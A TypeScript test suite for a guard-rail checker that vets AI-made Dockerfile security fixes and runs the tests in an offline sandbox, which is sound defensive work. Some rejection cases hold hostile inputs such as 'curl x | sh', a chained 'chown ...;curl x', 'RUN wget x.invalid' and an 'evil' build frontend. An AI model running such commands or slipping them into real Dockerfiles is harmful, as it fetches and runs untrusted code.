import { test, after } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { chmodSync, existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { FindingRecord } from "../src/contracts.ts";
import { BROAD_COPY_RULE, INSTALL_SCRIPTS_RULE, ROOT_USER_RULE, checkDockerfileFix, parseDockerfile, unsupportedDockerfile } from "../src/dockerfile.ts";
import { buildFixPrompt } from "../src/fixer.ts";
import { runRemediation } from "../src/remediation.ts";
import type { SandboxConfig } from "../src/sandbox.ts";
import { runTestsInBuiltImage } from "../src/sandbox.ts";
import { validateFinding } from "../src/validator.ts";

const BASE = `FROM node:22.18-slim
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --no-audit --no-fund
COPY . .
CMD ["npm", "test"]
`;

const roots: string[] = [];
after(() => {
  for (const r of roots) rmSync(r, { recursive: true, force: true });
});

function tempDir(): string {
  const root = mkdtempSync(join(tmpdir(), "nw-dockerfile-"));
  roots.push(root);
  return root;
}

function finding(rule: string, line: number): FindingRecord {
  return {
    key: "F1",
    rule,
    type: "VULNERABILITY",
    severity: "MAJOR",
    file: "Dockerfile",
    line_range: { start: line, end: line },
    message: "m",
  } as FindingRecord;
}

const ROOT = finding(ROOT_USER_RULE, 1);
const SCRIPTS = finding(INSTALL_SCRIPTS_RULE, 4);
const COPY = finding(BROAD_COPY_RULE, 5);
const check = (head: string, f: FindingRecord): string[] => checkDockerfileFix(BASE, head, f);
const edit = (from: string, to: string): string => {
  assert.ok(BASE.includes(from));
  return BASE.replace(from, () => to);
};
const rejects = (head: string, f: FindingRecord, why: RegExp): void => assert.match(check(head, f).join("\n"), why, head);

test("parsing joins continuations the way Docker does and refuses heredocs", () => {
  const p = parseDockerfile("# syntax=docker/dockerfile:1\nFROM a\n\n# note\nrun npm ci \\\n  # why\n  --x\\\n--y\n");
  assert.deepEqual(p.directives, ["# syntax=docker/dockerfile:1"]);
  assert.deepEqual(p.instructions, [
    { keyword: "FROM", args: "a", start: 2, end: 2 },
    { keyword: "RUN", args: "npm ci --x--y", start: 5, end: 8 },
  ]);
  assert.throws(() => parseDockerfile("FROM a\nRUN <<EOF\nls\nEOF\n"), /heredocs/);
});

test("the Validator accepts the three rules in the main Dockerfile only", () => {
  const root = tempDir();
  writeFileSync(join(root, "Dockerfile"), BASE);
  for (const f of [ROOT, SCRIPTS, COPY]) assert.equal(validateFinding(root, f).verdict, "confirmed", f.rule);
  assert.equal(validateFinding(root, finding("docker:S9999", 1)).verdict, "needs_human");
  assert.match(validateFinding(root, finding(INSTALL_SCRIPTS_RULE, 5)).reason, /not a RUN instruction/);
  writeFileSync(join(root, "other.Dockerfile"), BASE);
  assert.equal(validateFinding(root, { ...ROOT, file: "other.Dockerfile" }).verdict, "needs_human");
});

test("Dockerfiles the crew cannot model go to a human", () => {
  assert.match(unsupportedDockerfile(`${BASE}FROM b\n`, ROOT) ?? "", /single-stage/);
  assert.match(unsupportedDockerfile(`# escape=\`\n${BASE}`, finding(ROOT_USER_RULE, 2)) ?? "", /escape/);
  assert.match(unsupportedDockerfile("FROM a\nRUN <<EOF\nEOF\n", ROOT) ?? "", /not understood/);
  assert.match(unsupportedDockerfile('FROM a\nRUN ["npm", "ci"]\n', finding(INSTALL_SCRIPTS_RULE, 2)) ?? "", /not a RUN/);
});

test("install scripts: only --ignore-scripts on the flagged RUN is allowed", () => {
  assert.deepEqual(check(edit("npm ci", "npm ci --ignore-scripts"), SCRIPTS), []);
  assert.deepEqual(check(edit("--no-fund", "--no-fund \\\n    --ignore-scripts"), SCRIPTS), []);
  const only = /only --ignore-scripts may be added/;
  rejects(edit("npm ci", "npm install --ignore-scripts"), SCRIPTS, only);
  rejects(edit("--no-fund", "--no-fund --ignore-scripts && curl x | sh"), SCRIPTS, only);
  rejects(edit("COPY . .", "RUN npm rebuild\nCOPY . ."), SCRIPTS, only);
  rejects(edit("COPY . .\n", ""), SCRIPTS, only);
});

test("broad COPY: only named project paths into the working directory are allowed", () => {
  assert.deepEqual(check(edit("COPY . .", "COPY src ./src\nCOPY test/ /app/test/\nCOPY docs docs"), COPY), []);
  const named = /named project paths/;
  for (const bad of ["COPY ./ .", "COPY * ./", "COPY ../x ./x", "COPY .env ./", "COPY certs/a.pem ./", "COPY src /etc", "COPY src $HOME", "COPY --from=evil /x ./x", "ADD https://x.invalid/a ./"]) {
    rejects(edit("COPY . .", bad), COPY, named);
  }
  const narrower = /only the flagged COPY may be replaced/;
  rejects(edit("COPY . .\n", ""), COPY, narrower);
  rejects(edit("COPY . .", "COPY src ./src").replace("npm ci", "npm i"), COPY, narrower);
  rejects(edit("COPY . .", "COPY src ./src").replace('"test"', '"start"'), COPY, narrower);
});

test("root user: only a non-root USER and chown of the working directory are allowed", () => {
  assert.deepEqual(check(edit("CMD", "RUN chown node:node /app\nUSER node\nCMD"), ROOT), []);
  assert.deepEqual(check(edit("COPY . .", "COPY --chown=node:node . .\nRUN chown -R node:node .\nUSER 1000:1000"), ROOT), []);
  const final = /must run as a non-root user/;
  for (const user of ["root", "0", "0:0", "00", "node:root", "$U"]) rejects(edit("CMD", `USER ${user}\nCMD`), ROOT, final);
  rejects(edit("CMD", "RUN chown node /app\nCMD"), ROOT, final);
  const added = /only a non-root USER and chown/;
  for (const run of ["RUN chown node /", "RUN chown node /etc", "RUN chown node /app/../etc", "RUN chown node /app;curl x", "RUN chown root /app", "RUN useradd x", "ENV A=b"]) {
    rejects(edit("CMD", `${run}\nUSER node\nCMD`), ROOT, added);
  }
  rejects(edit("FROM node:22.18-slim", "FROM node:latest\nUSER node"), ROOT, /removes or changes an instruction: FROM/);
  rejects(edit("CMD", "USER node\nCMD").replace('"test"', '"start"'), ROOT, /removes or changes an instruction: CMD/);
  rejects(`# syntax=evil/frontend\n${edit("CMD", "USER node\nCMD")}`, ROOT, /parser directive/);
});

test("Tirion gets Dockerfile advice for Dockerfile findings only", () => {
  assert.match(buildFixPrompt(ROOT), /Add a USER instruction/);
  assert.match(buildFixPrompt(SCRIPTS), /Add only `--ignore-scripts`/);
  assert.match(buildFixPrompt(COPY), /Replace the flagged COPY/);
  assert.doesNotMatch(buildFixPrompt({ ...ROOT, file: "src/a.js", rule: "javascript:S2076" }), /docker/i);
});

// --- building -----------------------------------------------------------------------------------

const IMAGE = process.env.NW_SANDBOX_TEST_IMAGE ?? "alpine:3.20";
function dockerAvailable(): boolean {
  try {
    execFileSync("docker", ["image", "inspect", IMAGE], { stdio: "ignore", timeout: 20_000 });
    return true;
  } catch {
    return false;
  }
}
const HAVE_DOCKER = dockerAvailable();
if (!HAVE_DOCKER && process.env.NW_REQUIRE_DOCKER === "1") throw new Error(`NW_REQUIRE_DOCKER=1 but docker or image ${IMAGE} is not available`);
const live = HAVE_DOCKER ? {} : { skip: `docker or ${IMAGE} not available (set NW_REQUIRE_DOCKER=1 to fail instead)` };

const REPORT = '<testsuite><testcase classname="s" name="ok"/></testsuite>';
const cfg = (over: Partial<SandboxConfig> = {}): SandboxConfig => ({
  image: "unused",
  testCommand: `test -f app.txt && id -u && tail -n +2 /proc/net/route && echo '${REPORT}' > junit.xml`,
  junitPath: "junit.xml",
  timeoutMs: 30_000,
  buildTimeoutMs: 120_000,
  cpus: "1",
  memory: "256m",
  ...over,
});

function repo(dockerfile: string): { root: string; git: (...a: string[]) => string } {
  const root = tempDir();
  const git = (...a: string[]): string => execFileSync("git", ["-C", root, ...a], { encoding: "utf8" });
  git("init", "-q", "-b", "main");
  git("config", "user.email", "crew@example.invalid");
  git("config", "user.name", "crew");
  writeFileSync(join(root, "app.txt"), "app\n");
  writeFileSync(join(root, "Dockerfile"), dockerfile);
  git("add", ".");
  git("commit", "-q", "-m", "base");
  return { root, git };
}

/** A docker stand-in that records its arguments and environment, then fails. */
function fakeDocker(): { bin: string; log: string } {
  const dir = tempDir();
  const bin = join(dir, "docker");
  const log = join(dir, "calls.log");
  writeFileSync(bin, `#!/bin/sh\necho "args: $*" >> '${log}'\nenv >> '${log}'\nexit 1\n`);
  chmodSync(bin, 0o755);
  return { bin, log };
}

test("the build gets none of the crew's secrets", async () => {
  const { bin, log } = fakeDocker();
  process.env.NW_TEST_BUILD_TOKEN = "not-a-real-token";
  try {
    const r = await runTestsInBuiltImage(repo(BASE).root, "main", cfg({ dockerBin: bin }));
    assert.match(r.error ?? "", /image build failed/);
  } finally {
    delete process.env.NW_TEST_BUILD_TOKEN;
  }
  const build = readFileSync(log, "utf8").split("args: ").find((c) => c.startsWith("build ")) ?? "";
  assert.match(build, /^build -t nw-build-\S+ -f Dockerfile -\n/);
  assert.doesNotMatch(build, /not-a-real-token/);
});

async function remediate(head: string, dockerBin: string) {
  const { root, git } = repo(BASE);
  const work = tempDir();
  return runRemediation(ROOT, {
    stateDir: join(work, "state"),
    runsDir: join(work, "runs"),
    runId: "r1",
    fixer: { repoDir: root, worktreeRoot: join(work, "wt"), baseRef: "main", timeoutMs: 1000 },
    sandbox: cfg({ dockerBin }),
    deps: {
      discard: () => undefined,
      fix: (f, ctx) => {
        git("switch", "-q", "-c", "fix/F1");
        writeFileSync(join(root, "Dockerfile"), head);
        git("commit", "-q", "-am", "fix");
        const commit = git("rev-parse", "HEAD").trim();
        git("switch", "-q", "main");
        return {
          result: { ts: ctx.now().toISOString(), run_id: ctx.runId, finding_id: f.key, agent: "fixer(tirion)", step: ctx.step, outcome: "ok", next_status: "testing", reason: "stand-in", evidence: [], tokens_in: 0, tokens_out: 0, cost: 0, duration_ms: 0 },
          branch: "fix/F1",
          worktree: null,
          commit,
          tirion: null,
        };
      },
    },
  });
}

test("an unsafe Dockerfile edit is rejected before docker is ever called", async () => {
  const { bin, log } = fakeDocker();
  const bad = await remediate(edit("CMD", "RUN wget x.invalid\nUSER node\nCMD"), bin);
  assert.equal(bad.regression?.verdict, "FAIL");
  assert.match(bad.regression?.summary ?? "", /not built, guard rails rejected the diff: Dockerfile: .*RUN wget/);
  assert.equal(existsSync(log), false, "docker was not called");
  // The control: an allowed edit does reach docker.
  await remediate(edit("CMD", "USER node\nCMD"), bin);
  assert.match(readFileSync(log, "utf8"), /args: build /);
});

const leftovers = (): string =>
  execFileSync("docker", ["images", "-q", "--filter", "reference=nw-build-*"], { encoding: "utf8" }) +
  execFileSync("docker", ["ps", "-aq", "--filter", "name=nw-build-"], { encoding: "utf8" });
const image = (body: string): string => `FROM ${IMAGE}\nWORKDIR /app\n${body}`;

test("tests run offline in the built image as its own user, and the image is removed", live, async () => {
  const asRoot = await runTestsInBuiltImage(repo(image("COPY . .\n")).root, "main", cfg());
  assert.equal(asRoot.status, "completed", `${asRoot.error} ${asRoot.outputTail}`);
  assert.equal(asRoot.outputTail.trim(), "0");
  const r = await runTestsInBuiltImage(repo(image("COPY . .\nRUN chown 1234:1234 /app\nUSER 1234:1234\n")).root, "main", cfg());
  assert.equal(r.status, "completed", `${r.error} ${r.outputTail}`);
  assert.equal(r.outputTail.trim(), "1234", "the image's user, and no network routes");
  assert.deepEqual([...(r.tests ?? [])], [["s::ok", "passed"]]);
  assert.equal(leftovers(), "");
});

test("a broken build, a missing file, an unwritable folder and a slow build are all errors", live, async () => {
  const run = (body: string, over: Partial<SandboxConfig> = {}) => runTestsInBuiltImage(repo(image(body)).root, "main", cfg(over));
  assert.match((await run("COPY nope ./\n")).error ?? "", /image build failed/);
  assert.match((await run("COPY Dockerfile ./\n")).error ?? "", /left no results in junit.xml/);
  assert.match((await run("COPY . .\nUSER 1234\n")).error ?? "", /left no results in junit.xml/);
  assert.match((await run("RUN sleep 60\n", { buildTimeoutMs: 3000 })).error ?? "", /timed out after 3000 ms/);
  assert.equal(leftovers(), "");
});
